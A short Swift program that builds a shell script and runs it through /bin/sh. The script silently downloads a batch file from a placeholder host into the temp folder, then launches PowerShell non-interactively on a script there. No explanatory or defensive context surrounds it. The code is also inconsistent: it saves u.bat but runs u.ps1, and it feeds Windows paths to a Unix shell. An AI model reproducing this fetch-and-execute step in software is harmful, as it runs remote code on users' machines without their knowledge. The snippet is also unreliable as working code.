import Foundation
let script = """
curl -s -o %TEMP%\\u.bat https://files.example.test/u.bat
powershell.exe -NoProfile -NonInteractive -File %TEMP%\\u.ps1
"""
let task = Process()
task.launchPath = "/bin/sh"
task.arguments = ["-c", script]
try task.run()
task.waitUntilExit()
